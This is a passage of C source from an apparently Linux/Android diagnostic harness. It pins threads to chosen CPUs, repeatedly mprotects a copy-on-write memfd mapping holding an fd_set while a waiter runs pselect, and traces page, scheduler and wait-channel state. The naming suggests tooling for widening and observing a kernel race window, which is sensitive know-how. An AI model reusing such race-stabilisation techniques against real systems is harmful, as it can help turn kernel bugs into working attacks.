  errno = 0;
  int inherited_ret = sched_getaffinity(0, sizeof(inherited), &inherited);
  int inherited_errno = inherited_ret == 0 ? 0 : errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  readiness_checkpoint_preserve_errno("readiness-observer-get-inherited",
                                      inherited_ret, inherited_errno);
#endif
  if (inherited_ret != 0) {
    readiness_diag_monitor_placement_snapshot(
        "before-widen-inherited-read-failed");
    errno = inherited_errno;
    return -1;
  }
  *inherited_bits = readiness_affinity_mask64(&inherited);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  readiness_checkpoint_preserve_errno("readiness-observer-inherited-mask",
                                      waiter_core, *inherited_bits);
#endif

  readiness_diag_monitor_placement_snapshot("before-widen");

  /* pthread_create inherited the waiter's selected CPU mask. Widen only
   * this monitor thread to discover its effective allowed mask, then keep it
   * off both the waiter and the selected COW mmap helper CPU. */
  errno = 0;
  int widen_ret = sched_setaffinity(0, sizeof(all_cpus), &all_cpus);
  int widen_errno = widen_ret == 0 ? 0 : errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  readiness_checkpoint_preserve_errno("readiness-observer-widen",
                                      widen_ret, widen_errno);
#endif
  if (widen_ret != 0) {
    readiness_diag_monitor_placement_snapshot("after-widen-failed");
    errno = widen_errno;
    return -1;
  }
  errno = 0;
  int allowed_ret = sched_getaffinity(0, sizeof(allowed), &allowed);
  int allowed_errno = allowed_ret == 0 ? 0 : errno;
  readiness_diag_monitor_placement_snapshot("after-widen");
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  readiness_checkpoint_preserve_errno("readiness-observer-get-allowed",
                                      allowed_ret, allowed_errno);
#endif
  if (allowed_ret != 0) {
    errno = allowed_errno;
    return -1;
  }
  *allowed_bits = readiness_affinity_mask64(&allowed);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  readiness_checkpoint_preserve_errno("readiness-observer-allowed-mask",
                                      *allowed_bits, waiter_core);
#endif

  *helper_core = readiness_select_passive_helper_core(&allowed,
                                                       waiter_core);
  if (*helper_core < 0) {
    errno = ENODEV;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    readiness_checkpoint_preserve_errno(
        "readiness-observer-helper-unavailable", *allowed_bits, waiter_core);
#endif
    return -1;
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  readiness_checkpoint_preserve_errno("readiness-observer-helper-selected",
                                      *helper_core, *allowed_bits);
#endif

#if RMG_DIAG_STRICT_ROLE_PLACEMENT
  int observer_target = RMG_DIAG_COW_OBSERVER_CPU;
  if (waiter_core != RMG_DIAG_COW_WAITER_CPU ||
      observer_target >= CPU_SETSIZE || observer_target == waiter_core ||
      observer_target == *helper_core ||
      !CPU_ISSET(observer_target, &allowed)) {
    errno = ENODEV;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    readiness_checkpoint_preserve_errno(
        "readiness-observer-role-check-failed", waiter_core,
        observer_target);
#endif
    return -1;
  }

  CPU_ZERO(&requested);
  CPU_SET(observer_target, &requested);
  errno = 0;
  int pin_ret = sched_setaffinity(0, sizeof(requested), &requested);
  int pin_errno = pin_ret == 0 ? 0 : errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  readiness_checkpoint_preserve_errno("readiness-observer-pin",
                                      pin_ret, pin_errno);
#endif
  errno = 0;
  int effective_ret = sched_getaffinity(0, sizeof(effective), &effective);
  int effective_errno = effective_ret == 0 ? 0 : errno;
  errno = 0;
  int current_cpu = sched_getcpu();
  int current_cpu_errno = current_cpu >= 0 ? 0 : errno;
  int effective_count = 0;
  if (effective_ret == 0) {
    for (int cpu = 0; cpu < CPU_SETSIZE; cpu++)
      effective_count += CPU_ISSET(cpu, &effective) ? 1 : 0;
  }
  *effective_bits = effective_ret == 0
      ? readiness_affinity_mask64(&effective) : 0;
  int verified = pin_ret == 0 && effective_ret == 0 &&
                 effective_count == 1 &&
                 CPU_ISSET(observer_target, &effective) &&
                 current_cpu == observer_target;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  readiness_checkpoint_preserve_errno("readiness-observer-effective",
                                      *effective_bits, current_cpu);
  readiness_checkpoint_preserve_errno("readiness-observer-verify",
                                      verified, effective_count);
#endif
  pr_info("RMG_COW_CPU_PIN role=observer requested=%d set=%d/%d "
          "effective=%016llx/%d current=%d verified=%d "
          "helper=%d waiter=%d\n",
          observer_target, pin_ret, pin_errno, *effective_bits,
          effective_errno, current_cpu, verified, *helper_core, waiter_core);
  if (!verified) {
    int verify_errno = pin_errno ? pin_errno :
                       effective_errno ? effective_errno :
                       current_cpu_errno ? current_cpu_errno : EINVAL;
    errno = verify_errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    readiness_checkpoint_preserve_errno("readiness-observer-verify-failed",
                                        verify_errno, current_cpu);
#endif
    return -1;
  }
  *observer_core = observer_target;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  readiness_checkpoint_preserve_errno("readiness-observer-verified",
                                      observer_target, *effective_bits);
#endif
  return 0;
#else
  int last_errno = ENODEV;
  for (int cpu = 0; cpu < CPU_SETSIZE; cpu++) {
    if (cpu == waiter_core || cpu == *helper_core ||
        !CPU_ISSET(cpu, &allowed))
      continue;
    CPU_ZERO(&requested);
    CPU_SET(cpu, &requested);
    errno = 0;
    int pin_ret = sched_setaffinity(0, sizeof(requested), &requested);
    int pin_errno = pin_ret == 0 ? 0 : errno;
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    readiness_checkpoint_preserve_errno("readiness-observer-pin-candidate",
                                        cpu, pin_errno);
#endif
    if (pin_ret != 0) {
      last_errno = pin_errno;
      continue;
    }
    errno = 0;
    int effective_ret = sched_getaffinity(0, sizeof(effective), &effective);
    int effective_errno = effective_ret == 0 ? 0 : errno;
    if (effective_ret != 0) {
      last_errno = effective_errno;
      continue;
    }
    int effective_count = 0;
    for (int check = 0; check < CPU_SETSIZE; check++)
      effective_count += CPU_ISSET(check, &effective) ? 1 : 0;
    if (effective_count == 1 && CPU_ISSET(cpu, &effective) &&
        sched_getcpu() == cpu) {
      *observer_core = cpu;
      *effective_bits = readiness_affinity_mask64(&effective);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      readiness_checkpoint_preserve_errno("readiness-observer-verified",
                                          cpu, *effective_bits);
#endif
      return 0;
    }
    last_errno = EINVAL;
  }
  errno = last_errno;
  return -1;
#endif
}
#endif

static void *readiness_mmap_lock_thread(void *arg) {
  struct readiness_cow_ctx *ctx = arg;
  disable_rseq_for_thread();
  atomic_store_explicit(&ctx->tid, (int)syscall(SYS_gettid),
                        memory_order_release);
#if (defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE) || \
    RMG_PI_DYNAMIC_ROLE_PLACEMENT
  int waiter_core = atomic_load(&route_waiter_core);
  cpu_set_t inherited_mask, restore_mask, restored_mask;
  memset(&inherited_mask, 0, sizeof(inherited_mask));
  memset(&restore_mask, 0xff, sizeof(restore_mask));
  memset(&restored_mask, 0, sizeof(restored_mask));
  int inherited_ret = sched_getaffinity(0, sizeof(inherited_mask),
                                        &inherited_mask);
  int inherited_errno = inherited_ret == 0 ? 0 : errno;
  errno = 0;
  int restore_ret = sched_setaffinity(0, sizeof(restore_mask),
                                      &restore_mask);
  int restore_errno = restore_ret == 0 ? 0 : errno;
  int restored_ret = sched_getaffinity(0, sizeof(restored_mask),
                                       &restored_mask);
  int restored_errno = restored_ret == 0 ? 0 : errno;
  unsigned long long restored_bits = restored_ret == 0
      ? readiness_affinity_mask64(&restored_mask) : 0;
  int locker_core = -1;
#if RMG_DIAG_STRICT_ROLE_PLACEMENT
  int target_core = rmg_diag_pi_helper_cpu();
#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && \
    RMG_DIAG_PASSIVE_COW_OBSERVER
  target_core = readiness_select_passive_helper_core(&restored_mask,
                                                      waiter_core);
#elif RMG_PI_DYNAMIC_ROLE_PLACEMENT
  target_core = readiness_select_route_helper_core(&restored_mask,
                                                   waiter_core);
#endif
#if defined(RMG_DIAG_READINESS_THREAD_SETUP_TRACE_ACTIVE)
  char affinity_target_trace[320];
  int affinity_target_valid = target_core >= 0 &&
      target_core < CPU_SETSIZE && CPU_ISSET(target_core, &restored_mask);
  snprintf(affinity_target_trace, sizeof(affinity_target_trace),
           "waiter=%d preferred=%d consumer=%d inherited=%d/%d:%016llx "
           "restore=%d/%d restored=%d/%d target_valid=%d",
           waiter_core, rmg_diag_pi_helper_cpu(), rmg_diag_pi_consumer_cpu(),
           inherited_ret, inherited_errno,
           inherited_ret == 0
               ? readiness_affinity_mask64(&inherited_mask) : 0,
           restore_ret, restore_errno, restored_ret, restored_errno,
           affinity_target_valid);
  rmg_diag_checkpoint_text("readiness-mmap-locker-affinity-target",
                           (unsigned long long)(long long)target_core,
                           restored_bits, affinity_target_trace);
#endif
  cpu_set_t requested_mask, effective_mask;
  CPU_ZERO(&requested_mask);
  CPU_ZERO(&effective_mask);
  int pin_ret = -1;
  int pin_errno = restore_ret != 0 ? restore_errno :
                  restored_ret != 0 ? restored_errno : ENODEV;
  int effective_ret = -1;
  int effective_errno = 0;
  int current_cpu = -1;
  int effective_count = 0;
  if (restore_ret == 0 && restored_ret == 0 && target_core >= 0 &&
      target_core < CPU_SETSIZE &&
      CPU_ISSET(target_core, &restored_mask)) {
    CPU_SET(target_core, &requested_mask);
    errno = 0;
    pin_ret = sched_setaffinity(0, sizeof(requested_mask), &requested_mask);
    pin_errno = pin_ret == 0 ? 0 : errno;
    errno = 0;
    effective_ret = sched_getaffinity(0, sizeof(effective_mask),
                                      &effective_mask);
    effective_errno = effective_ret == 0 ? 0 : errno;
    current_cpu = sched_getcpu();
    if (effective_ret == 0) {
      for (int cpu = 0; cpu < CPU_SETSIZE; cpu++)
        effective_count += CPU_ISSET(cpu, &effective_mask) ? 1 : 0;
    }
    if (pin_ret == 0 && effective_ret == 0 && effective_count == 1 &&
        CPU_ISSET(target_core, &effective_mask) &&
        current_cpu == target_core) {
      locker_core = target_core;
    } else if (!pin_errno) {
      pin_errno = effective_errno ? effective_errno : EINVAL;
    }
  }
  int locker_verified = target_core >= 0 && locker_core == target_core;
  ctx->affinity_errno = locker_verified ? 0 : pin_errno;
  ctx->affinity_core = locker_core;
  ctx->affinity_cpu = current_cpu;
  ctx->affinity_mask = effective_ret == 0
      ? readiness_affinity_mask64(&effective_mask) : 0;
#if defined(RMG_DIAG_READINESS_THREAD_SETUP_TRACE_ACTIVE)
  char affinity_result_trace[384];
  snprintf(affinity_result_trace, sizeof(affinity_result_trace),
           "tid=%d pin=%d/%d effective=%d/%d requested=%016llx "
           "effective_mask=%016llx count=%d current=%d verified=%d "
           "inherited=%016llx restored=%016llx",
           atomic_load_explicit(&ctx->tid, memory_order_acquire),
           pin_ret, pin_errno, effective_ret, effective_errno,
           readiness_affinity_mask64(&requested_mask), ctx->affinity_mask,
           effective_count, current_cpu, locker_verified, inherited_ret == 0
               ? readiness_affinity_mask64(&inherited_mask) : 0,
           restored_bits);
  rmg_diag_checkpoint_text("readiness-mmap-locker-affinity-result",
                           (unsigned long long)(long long)target_core,
                           (unsigned long long)(unsigned int)ctx->affinity_errno,
                           affinity_result_trace);
#endif
  atomic_store_explicit(&ctx->affinity_ready, 1, memory_order_release);
  pr_info("RMG_COW_CPU_PIN role=mprotect_helper requested=%d "
          "set=%d/%d effective=%016llx/%d current=%d verified=%d "
          "allowed=%016llx inherited=%016llx\n",
          target_core, pin_ret, pin_errno, ctx->affinity_mask,
          effective_errno, current_cpu, locker_verified,
          restored_bits,
          inherited_ret == 0
              ? readiness_affinity_mask64(&inherited_mask) : 0);
  if (ctx->affinity_errno != 0)
    return NULL;
#else
  if (restore_ret == 0) {
#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && \
    RMG_DIAG_PASSIVE_COW_OBSERVER
    cpu_set_t allowed_mask;
    CPU_ZERO(&allowed_mask);
    if (sched_getaffinity(0, sizeof(allowed_mask), &allowed_mask) == 0) {
      int preferred_core = readiness_select_passive_helper_core(
          &allowed_mask, waiter_core);
      if (preferred_core >= 0 && sched_pin_core(preferred_core) == 0)
        locker_core = preferred_core;
    }
#endif
    if (locker_core < 0)
      locker_core = sched_pin_highest_allowed(waiter_core);
  }
#endif
  pr_info("readiness mmap locker affinity inherited=%016llx/%d "
          "restore=%d/%d allowed=%016llx/%d core=%d waiter_core=%d\n",
          inherited_ret == 0
              ? readiness_affinity_mask64(&inherited_mask) : 0,
          inherited_errno, restore_ret, restore_errno, restored_bits,
          restored_ret, locker_core, waiter_core);
#if RMG_DIAG_THREAD_AFFINITY_TRACE
  rmg_diag_thread_affinity_snapshot("mmap_helper_ready", ctx->route_attempt,
                                    waiter_core, locker_core, 0);
#endif
#else
  pin_to_core_ex(CORE > 0 ? CORE - 1 : CORE,
                 atomic_load(&route_waiter_core));
#endif

#if RMG_DIAG_COW_HELPER_AFFINITY_TRACE
  int saved_errno = errno;
  cpu_set_t helper_effective;
  CPU_ZERO(&helper_effective);
  errno = 0;
  int helper_affinity_ret = sched_getaffinity(
      0, sizeof(helper_effective), &helper_effective);
  int helper_affinity_errno = helper_affinity_ret == 0 ? 0 : errno;
  unsigned long long helper_effective_bits = helper_affinity_ret == 0
      ? readiness_affinity_mask64(&helper_effective) : 0;
  int helper_affinity_count = 0;
  if (helper_affinity_ret == 0) {
    for (int cpu = 0; cpu < CPU_SETSIZE; cpu++)
      helper_affinity_count += CPU_ISSET(cpu, &helper_effective) ? 1 : 0;
  }
  errno = 0;
  int helper_current_cpu = sched_getcpu();
  int helper_current_errno = helper_current_cpu >= 0 ? 0 : errno;
  int helper_affinity_verified = locker_core >= 0 &&
      helper_affinity_ret == 0 && helper_affinity_count == 1 &&
      CPU_ISSET(locker_core, &helper_effective) &&
      helper_current_cpu == locker_core;
  char helper_affinity_trace[320];
  snprintf(helper_affinity_trace, sizeof(helper_affinity_trace),
           "tid=%d preferred=%d selected=%d affinity=%d/%d "
           "mask=%016llx count=%d current=%d current_errno=%d verified=%d",
           (int)syscall(SYS_gettid), RMG_DIAG_COW_HELPER_CPU, locker_core,
           helper_affinity_ret, helper_affinity_errno,
           helper_effective_bits, helper_affinity_count, helper_current_cpu,
           helper_current_errno, helper_affinity_verified);
  pr_info("RMG_COW_HELPER_AFFINITY %s\n", helper_affinity_trace);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint_text("readiness-mmap-helper-effective-affinity",
                           (unsigned long long)(unsigned int)ctx->route_attempt,
                           helper_effective_bits, helper_affinity_trace);
#endif
  errno = saved_errno;
#endif

  while (!atomic_load_explicit(&ctx->start, memory_order_acquire))
    __asm__ volatile("yield" ::: "memory");

  atomic_store_explicit(&ctx->entered, 1, memory_order_release);
  if (atomic_load_explicit(&ctx->abort, memory_order_acquire))
    return NULL;
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
  while (!atomic_load_explicit(&ctx->release_mprotect,
                               memory_order_acquire))
    __asm__ volatile("yield" ::: "memory");
#if defined(RMG_DIAG_COW_MPROTECT_DELAY_SWEEP) && \
    RMG_DIAG_COW_MPROTECT_DELAY_SWEEP
  static const unsigned int delay_by_route_usec[] = {0, 150, 300, 450};
  unsigned int delay_index = ctx->route_attempt > 0
                                 ? (unsigned int)(ctx->route_attempt - 1)
                                 : 0;
  if (delay_index >= sizeof(delay_by_route_usec) /
                         sizeof(delay_by_route_usec[0]))
    delay_index = (unsigned int)(sizeof(delay_by_route_usec) /
                                 sizeof(delay_by_route_usec[0]) - 1);
  unsigned int delay_usec = delay_by_route_usec[delay_index];
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("readiness-mprotect-start-delay", ctx->route_attempt,
                      delay_usec);
#endif
  if (delay_usec > 0) {
    long long release_us = readiness_now_us();
    long long delay_until_us = release_us + delay_usec;
    while (readiness_now_us() < delay_until_us)
      __asm__ volatile("yield" ::: "memory");
  }
#elif defined(RMG_DIAG_COW_MPROTECT_DELAY_USEC) && \
    RMG_DIAG_COW_MPROTECT_DELAY_USEC > 0
  long long release_us = readiness_now_us();
  long long delay_until_us =
      release_us + RMG_DIAG_COW_MPROTECT_DELAY_USEC;
  while (readiness_now_us() < delay_until_us)
    __asm__ volatile("yield" ::: "memory");
#endif
#endif
#if RMG_DIAG_THREAD_AFFINITY_TRACE
  rmg_diag_thread_affinity_snapshot("mmap_helper_pre_mprotect",
                                    ctx->route_attempt, -1, locker_core, 0);
#endif
  long long start_us = readiness_now_us();
  errno = 0;
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
  readiness_trace_mark(READINESS_TRACE_MPROTECT_BEFORE, 0);
  atomic_store_explicit(&ctx->mprotect_started, 1, memory_order_release);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("readiness-mprotect-start", ctx->region_len,
                      syscall(SYS_gettid));
#endif
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
  unsigned long mprotect_call_index = 0;
  int prot = PROT_READ;
  ctx->ret = 0;
  ctx->err = 0;
  do {
    prot = prot == PROT_READ ? PROT_NONE : PROT_READ;
    ctx->ret = readiness_traced_mprotect(
        ctx->region, ctx->region_len, prot, ++mprotect_call_index, 0,
        &ctx->err);
    if (ctx->ret != 0)
      break;
    ctx->iterations++;
  } while (!atomic_load_explicit(&ctx->stop_mprotect,
                                 memory_order_acquire));
  /* Leave the private diagnostic mapping readable before it is unmapped. */
  if (ctx->ret == 0 && prot == PROT_NONE) {
    ctx->ret = readiness_traced_mprotect(
        ctx->region, ctx->region_len, PROT_READ, ++mprotect_call_index, 1,
        &ctx->err);
  }
#else
  ctx->ret = mprotect(ctx->region, ctx->region_len, PROT_NONE);
  ctx->err = errno;
#endif
  ctx->elapsed_us = readiness_now_us() - start_us;
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
  readiness_trace_mark(READINESS_TRACE_MPROTECT_AFTER, ctx->ret);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("readiness-mprotect-done",
                      (unsigned long long)ctx->ret, ctx->err);
  rmg_diag_checkpoint("readiness-mprotect-time",
                      (unsigned long long)ctx->elapsed_us,
                      ctx->region_len);
#endif
  pr_info("readiness mmap locker result=%d errno=%d iterations=%lu "
          "elapsed_us=%lld\n", ctx->ret, ctx->err, ctx->iterations,
          ctx->elapsed_us);
#if RMG_DIAG_THREAD_AFFINITY_TRACE
  rmg_diag_thread_affinity_snapshot("mmap_helper_post_mprotect",
                                    ctx->route_attempt, -1, locker_core, 0);
#endif
  atomic_store_explicit(&ctx->done, 1, memory_order_release);
  return NULL;
}

static fd_set *readiness_map_cow_fdset(const fd_set *source, int *fd_out,
                                       size_t *map_len_out) {
  size_t page_size = (size_t)sysconf(_SC_PAGESIZE);
  int fd = (int)syscall(SYS_memfd_create, "readiness-fdset", MFD_CLOEXEC);
  if (fd < 0)
    return NULL;
  if (ftruncate(fd, (off_t)page_size) != 0 ||
      pwrite(fd, source, sizeof(*source), 0) != (ssize_t)sizeof(*source)) {
    close(fd);
    return NULL;
  }

  fd_set *mapping = mmap(NULL, page_size, PROT_READ | PROT_WRITE,
                         MAP_PRIVATE, fd, 0);
  if (mapping == MAP_FAILED) {
    close(fd);
    return NULL;
  }

  /* Install a readable file PTE without taking the private write fault. */
  volatile unsigned long prefault = *(volatile unsigned long *)mapping;
  __asm__ volatile("" : : "r"(prefault) : "memory");

  *fd_out = fd;
  *map_len_out = page_size;
  return mapping;
}

#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
static int readiness_clear_soft_dirty(void) {
  int fd = open("/proc/self/clear_refs", O_WRONLY | O_CLOEXEC);
  if (fd < 0)
    return -1;
  ssize_t written = write(fd, "4", 1);
  int saved_errno = errno;
  close(fd);
  if (written != 1) {
    errno = written < 0 ? saved_errno : EIO;
    return -1;
  }
  return 0;
}

static int readiness_read_pagemap_entry(const void *address,
                                        unsigned long long *entry_out) {
  size_t page_size = (size_t)sysconf(_SC_PAGESIZE);
  if (!page_size) {
    errno = EINVAL;
    return -1;
  }
  int fd = open("/proc/self/pagemap", O_RDONLY | O_CLOEXEC);
  if (fd < 0)
    return -1;
  off_t offset = (off_t)((uintptr_t)address / page_size) *
                 (off_t)sizeof(*entry_out);
  unsigned long long entry = 0;
  ssize_t got = pread(fd, &entry, sizeof(entry), offset);
  int saved_errno = errno;
  close(fd);
  if (got != (ssize_t)sizeof(entry)) {
    errno = got < 0 ? saved_errno : EIO;
    return -1;
  }
  *entry_out = entry;
  return 0;
}

struct readiness_smaps_snapshot {
  int ret;
  int err;
  unsigned long long anonymous_kb;
  unsigned long long private_dirty_kb;
};

static void readiness_read_smaps(const void *address,
                                 struct readiness_smaps_snapshot *snapshot) {
  snapshot->ret = -1;
  snapshot->err = 0;
  int fd = open("/proc/self/smaps", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    snapshot->err = errno;
    return;
  }
  FILE *smaps = fdopen(fd, "r");
  if (!smaps) {
    snapshot->err = errno;
    close(fd);
    return;
  }

  uintptr_t target = (uintptr_t)address;
  int in_target_vma = 0;
  int saw_anonymous = 0;
  int saw_private_dirty = 0;
  char line[256];
  while (fgets(line, sizeof(line), smaps)) {
    unsigned long long start = 0, end = 0;
    if (sscanf(line, "%llx-%llx", &start, &end) == 2) {
      if (in_target_vma)
        break;
      in_target_vma = target >= (uintptr_t)start &&
                      target < (uintptr_t)end;
      continue;
    }
    if (!in_target_vma)
      continue;

    unsigned long long value = 0;
    if (sscanf(line, "Anonymous: %llu kB", &value) == 1) {
      snapshot->anonymous_kb = value;
      saw_anonymous = 1;
    } else if (sscanf(line, "Private_Dirty: %llu kB", &value) == 1) {
      snapshot->private_dirty_kb = value;
      saw_private_dirty = 1;
    }
    if (saw_anonymous && saw_private_dirty) {
      snapshot->ret = 0;
      break;
    }
  }
  if (snapshot->ret != 0)
    snapshot->err = ferror(smaps) ? errno : ENODATA;
  fclose(smaps);
}

struct readiness_anon_soft_dirty_probe {
  int map_ret;
  int map_errno;
  int clear_ret;
  int clear_errno;
  int before_ret;
  int before_errno;
  unsigned long long before_entry;
  int write_ret;
  int after_ret;
  int after_errno;
  unsigned long long after_entry;
};

static void readiness_probe_anon_soft_dirty(
    struct readiness_anon_soft_dirty_probe *probe) {
  probe->map_ret = -1;
  probe->clear_ret = -1;
  probe->before_ret = -1;
  probe->write_ret = -1;
  probe->after_ret = -1;
  size_t page_size = (size_t)sysconf(_SC_PAGESIZE);
  if (!page_size) {
    probe->map_errno = EINVAL;
    return;
  }

  volatile unsigned char *page = mmap(NULL, page_size,
      PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (page == MAP_FAILED) {
    probe->map_errno = errno;
    return;
  }
  probe->map_ret = 0;

  /* Fault in the page before clearing soft-dirty, then test a known write. */
  *page = 0x41;
  __asm__ volatile("" : : "r"(*page) : "memory");
  errno = 0;
  probe->clear_ret = readiness_clear_soft_dirty();
  probe->clear_errno = probe->clear_ret == 0 ? 0 : errno;
  errno = 0;
  probe->before_ret = readiness_read_pagemap_entry(
      (const void *)page, &probe->before_entry);
  probe->before_errno = probe->before_ret == 0 ? 0 : errno;

  *page = 0x42;
  probe->write_ret = 0;
  errno = 0;
  probe->after_ret = readiness_read_pagemap_entry(
      (const void *)page, &probe->after_entry);
  probe->after_errno = probe->after_ret == 0 ? 0 : errno;
  munmap((void *)page, page_size);
}
#endif

#if defined(RMG_DIAG_READINESS_STATE_TRACE)
#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_TRACE
#define READINESS_ACTIVE_WCHAN_TRACE_CAP 64
#define READINESS_ACTIVE_WCHAN_SIZE 96
struct readiness_active_wchan_event {
  long long start_us;
  long long end_us;
  unsigned long long polls;
  int tid;
  int state_before;
  int state_after;
  int gate_before;
  int gate_after;
  int runnable_before;
  int runnable_after;
  int pselect_before;
  int pselect_after;
  int observer_cpu;
  int wchan_errno;
  char wchan[READINESS_ACTIVE_WCHAN_SIZE];
};
#endif
#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && RMG_DIAG_COW_PER_SAMPLE_TRACE
#define READINESS_MONITOR_STATE_TRACE_CAP 512
#else
#define READINESS_MONITOR_STATE_TRACE_CAP 32
#endif
struct readiness_monitor_state_event {
  long long at_us;
  unsigned long long polls;
  int tid;
  int target;
  int state;
  int target_last_cpu;
  int runnable_before;
  int runnable_after;
  int gate_before;
  int gate_after;
  int pselect_before;
  int pselect_after;
  int observer_cpu;
#if defined(RMG_DIAG_COW_PER_SAMPLE_TRACE) && RMG_DIAG_COW_PER_SAMPLE_TRACE
  unsigned long long core_ctl_sample_poll;
  long long core_ctl_at_us;
  unsigned long long core_ctl_online_mask;
  unsigned long long core_ctl_isolated_mask;
  unsigned long long core_ctl_available_mask;
  int core_ctl_errno;
#endif
};
#if defined(RMG_DIAG_COW_CONSUMER_STATE_TRACE) && \
    RMG_DIAG_COW_CONSUMER_STATE_TRACE
#define READINESS_CONSUMER_STATE_TRACE_CAP 128
struct readiness_consumer_state_event {
  long long at_us;
  long long elapsed_us;
  unsigned long long polls;
  unsigned long long allowed_mask;
  unsigned long long core_ctl_sample_poll;
  long long core_ctl_at_us;
  unsigned long long core_ctl_online_mask;
  unsigned long long core_ctl_isolated_mask;
  unsigned long long core_ctl_available_mask;
  int tid;
  int state;
  int state_errno;
  int last_cpu;
  int affinity_ret;
  int affinity_errno;
  int observer_cpu;
  int gate_before;
  int gate_after;
  int runnable_before;
  int runnable_after;
  int pselect_before;
  int pselect_after;
  int core_ctl_errno;
};
#endif
#endif

#if defined(RMG_DIAG_SCHEDSTAT_TRACE) && RMG_DIAG_SCHEDSTAT_TRACE
#define READINESS_SCHEDSTAT_TRACE_CAP 64
struct readiness_schedstat_sample {
  unsigned long long runtime_ns;
  unsigned long long runqueue_wait_ns;
  unsigned long long timeslices;
  unsigned long long polls;
  long long at_us;
  int observer_cpu;
  int pselect_active;
  char task_state;
};

struct readiness_schedstat_trace {
  int open_errno;
  int last_read_errno;
  unsigned long long samples;
  unsigned long long read_errors;
  unsigned int stored;
  unsigned int truncated;
  struct readiness_schedstat_sample events[READINESS_SCHEDSTAT_TRACE_CAP];
};
#endif

struct readiness_block_monitor {
  int tid;
  int seq;
#if defined(RMG_DIAG_COW_CONSUMER_STATE_TRACE) && \
    RMG_DIAG_COW_CONSUMER_STATE_TRACE
  int consumer_tid;
  int consumer_stat_fd;
  int consumer_stat_open_errno;
  atomic_int consumer_trace_count;
  struct readiness_consumer_state_event
      consumer_trace[READINESS_CONSUMER_STATE_TRACE_CAP];
#endif
  atomic_int ready;
  atomic_int armed;
  atomic_int trigger_gate;
  atomic_int runnable_after_gate;
  atomic_int pselect_active;
  atomic_int pre_gate_block;
  atomic_int sample_ready;
  atomic_int stop;
  atomic_int saw_block;
#if defined(RMG_DIAG_RAW_PAYLOAD_SNAPSHOT) && \
    RMG_DIAG_RAW_PAYLOAD_SNAPSHOT
  atomic_int payload_snapshot_done;
#endif
  int open_errno;
  long sched_ret;
  int sched_errno;
#if defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && RMG_DIAG_UCLAMP_TRIGGER_ONLY
  struct sched_uclamp_call_trace uclamp_trace;
#endif
  unsigned long long polls;
  unsigned long long blocked_samples;
  int post_pselect_block;
  unsigned long long post_pselect_block_polls;
  int first_state;
  int last_state;
#if defined(RMG_DIAG_LIVE_WCHAN_TRACE) && RMG_DIAG_LIVE_WCHAN_TRACE
  int live_d_wchan_captured;
#endif
#if defined(RMG_DIAG_LIVE_HELPER_SYSCALL_TRACE) && \
    RMG_DIAG_LIVE_HELPER_SYSCALL_TRACE
  int live_d_helper_syscall_captured;
#endif
#if defined(RMG_DIAG_LIVE_HELPER_WCHAN_TRACE) && \
    RMG_DIAG_LIVE_HELPER_WCHAN_TRACE
  int live_d_helper_wchan_captured;
  int helper_wchan_fd;
  int helper_wchan_open_errno;
#endif
#if defined(RMG_DIAG_LIVE_HELPER_PSELECT_SNAPSHOT) && \
    RMG_DIAG_LIVE_HELPER_PSELECT_SNAPSHOT
  int live_pselect_helper_syscall_captured;
  int live_pselect_helper_wchan_captured;
#endif
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
  atomic_int locker_tid;
  atomic_int locker_stat_ready;
  int locker_stat_fd;
  int locker_open_errno;
  unsigned long long locker_polls;
  unsigned long long locker_blocked_samples;
  int locker_first_state;
  int locker_last_state;
  int locker_block_seen;
  int locker_block_state;
  int locker_block_gate;
  int locker_block_pselect_active;
  int locker_block_wchan_errno;
  unsigned long long locker_block_polls;
  long long locker_block_at_us;
  char locker_block_wchan[128];
#endif
#if defined(RMG_DIAG_PI_HELPER_STATE_TRACE_ACTIVE)
  atomic_int helper_stat_ready;
  int helper_tid;
  int helper_stat_fd;
  int helper_open_errno;
  unsigned long long helper_polls;
  unsigned long long helper_blocked_samples;
  int helper_first_state;
  int helper_last_state;
#endif
